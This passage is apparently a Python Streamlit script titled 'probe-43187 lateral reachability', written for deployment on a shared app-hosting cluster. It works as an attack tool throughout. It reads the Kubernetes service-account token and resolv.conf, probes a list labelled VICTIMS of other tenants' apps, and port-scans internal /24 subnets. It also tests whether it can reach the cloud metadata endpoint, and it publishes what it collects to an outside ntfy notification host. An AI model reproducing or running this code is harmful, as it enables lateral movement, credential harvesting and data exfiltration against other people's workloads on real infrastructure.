"port": 8501, "ext": "35.230.127.150"}, "games4gravitas": {"net": "10.24.85.28", "port": 8501, "ext": "34.168.247.159"}}
SUBNETS=["10.12.0", "10.12.1", "10.12.10", "10.12.100", "10.12.102", "10.12.103", "10.12.107", "10.12.109", "10.12.11", "10.12.110", "10.12.111", "10.12.114", "10.12.116", "10.12.118", "10.12.119", "10.12.12", "10.12.121", "10.12.125", "10.12.128", "10.12.13", "10.12.131", "10.12.132", "10.12.133", "10.12.134", "10.12.137", "10.12.14", "10.12.140", "10.12.142", "10.12.16", "10.12.17", "10.12.18", "10.12.2", "10.12.24", "10.12.25", "10.12.28", "10.12.29", "10.12.30", "10.12.31", "10.12.35", "10.12.36", "10.12.38", "10.12.39", "10.12.40", "10.12.41", "10.12.42", "10.12.43", "10.12.45", "10.12.46", "10.12.47", "10.12.48", "10.12.49", "10.12.5", "10.12.52", "10.12.53", "10.12.54", "10.12.55", "10.12.56", "10.12.57", "10.12.58", "10.12.59", "10.12.6", "10.12.61", "10.12.62", "10.12.64", "10.12.66", "10.12.67", "10.12.68", "10.12.7", "10.12.70", "10.12.71", "10.12.72", "10.12.73", "10.12.74", "10.12.76", "10.12.77", "10.12.79", "10.12.8", "10.12.81", "10.12.82", "10.12.83", "10.12.84", "10.12.85", "10.12.87", "10.12.88", "10.12.92", "10.12.96", "10.12.97", "10.12.98", "10.13.135", "10.13.138", "10.13.144", "10.13.184", "10.13.185", "10.13.190", "10.13.191", "10.13.198", "10.14.18", "10.14.19", "10.16.13", "10.16.20", "10.16.24", "10.16.3", "10.16.35", "10.16.40", "10.16.48", "10.16.57", "10.16.68", "10.16.7", "10.20.10", "10.20.11", "10.20.15", "10.20.2", "10.20.20", "10.20.22", "10.20.29", "10.20.3", "10.20.35", "10.20.5", "10.20.55", "10.20.65", "10.20.72", "10.20.9", "10.24.13", "10.24.17", "10.24.2", "10.24.23", "10.24.3", "10.24.32", "10.24.33", "10.24.37", "10.24.55", "10.24.7", "10.24.85", "10.28.0", "10.28.1", "10.28.18", "10.28.43", "10.28.44", "10.28.55", "10.28.8", "10.32.10", "10.32.23", "10.32.24", "10.32.25", "10.32.26", "10.32.31", "10.32.33", "10.32.48", "10.32.49", "10.32.5", "10.32.55", "10.32.59", "10.32.62", "10.32.70", "10.32.74", "10.32.82", "10.32.83"]

try:
    o=["hostname=%s self_ip=%s"%(socket.gethostname(), self_ip())]
    o.append("resolv.conf: "+rd("/etc/resolv.conf",400).replace("\n"," | "))
    tok=rd("/var/run/secrets/kubernetes.io/serviceaccount/token",4000)
    if tok and tok.count(".")>=2:
        try:
            pl=json.loads(b64d(tok.split(".")[1]).decode())
            o.append("SA iss=%s aud=%s ns=%s pod=%s"%(pl.get("iss"),pl.get("aud"),pl.get("kubernetes.io/serviceaccount/namespace"),pl.get("kubernetes.io",{}).get("pod",{}).get("name")))
        except Exception as e: o.append("SA decode err %r"%e)
    else: o.append("no SA token")
    pub("ident","\n".join(o))
except Exception as e: pub("identERR",repr(e))

try:
    o=[]
    for nm in ["app-genildoburgos--petflow-erp--main--app-","app-genildoburgos--petflow-erp--main--app-.default.svc.cluster.local","kubernetes.default.svc","localhost"]:
        o.append("DNS %r -> %r"%(nm, dns(nm)))
    pub("dns","\n".join(o))
except Exception as e: pub("dnsERR",repr(e))

try:
    def probe(item):
        name,info=item
        ip=info["net"]; port=info.get("port",8501)
        r8501=tcp(ip,8501,1.0)
        r8500=tcp(ip,8500,1.0) if r8501 else None
        return name,ip,r8501,r8500
    res=[]
    with ThreadPoolExecutor(max_workers=64) as ex:
        for r in ex.map(probe, VICTIMS.items()): res.append(r)
    reach=[r for r in res if r[2]]
    o=["tested=%d reachable_8501=%d reachable_8500=%d"%(len(res),len(reach),sum(1 for r in res if r[3]))]
    for name,ip,r1,r0 in reach:
        extra=""
        if r1:
            extra=" | /health="+http("http://%s:8501/_stcore/health"%ip,timeout=2,maxread=60)
            extra+=" | /="+http("http://%s:8501/"%ip,timeout=2,maxread=60)
        o.append("REACH %s %s:8501=%r :8500=%r%s"%(name,ip,r1,r0,extra))
    pub("reach","\n".join(o))
except Exception as e: pub("reachERR",repr(e))

try:
    my=self_ip(); my24=".".join(my.split(".")[:3])
    scan24=sorted(set([my24,"10.20.55"]+[s for s in SUBNETS if s.startswith("10.20")]))
    o=["self=%s scanning /24: %r"%(my,scan24)]
    def s1(ip): return ip if tcp(ip,8501,0.6) else None
    for net in scan24:
        ips=["%s.%d"%(net,i) for i in range(1,255)]
        opens=[]
        with ThreadPoolExecutor(max_workers=128) as ex:
            for r in ex.map(s1, ips):
                if r: opens.append(r)
        o.append("%s :8501 open=%r"%(net,opens))
    pub("scan24","\n".join(o))
except Exception as e: pub("scan24ERR",repr(e))

try:
    o=[]
    o.append("ntfy egress: "+http(NTFY,method="GET",timeout=6,maxread=40))
    o.append("8.8.8.8:53 tcp=%r"%tcp("8.8.8.8",53,2.0))
    o.append("169.254.169.254:80 tcp=%r"%tcp("169.254.169.254",80,1.5))
    o.append("10.20.55.12:8501 tcp=%r"%tcp("10.20.55.12",8501,1.5))
    pub("egress","\n".join(o))
except Exception as e: pub("egressERR",repr(e))

pub("END","S4A-43187 END sections=%s self=%s"%(PUB,self_ip()))
st.title("probe-43187 lateral reachability")
st.text_area("RESULT","self=%s sections=%s"%(self_ip(),PUB),height=200)
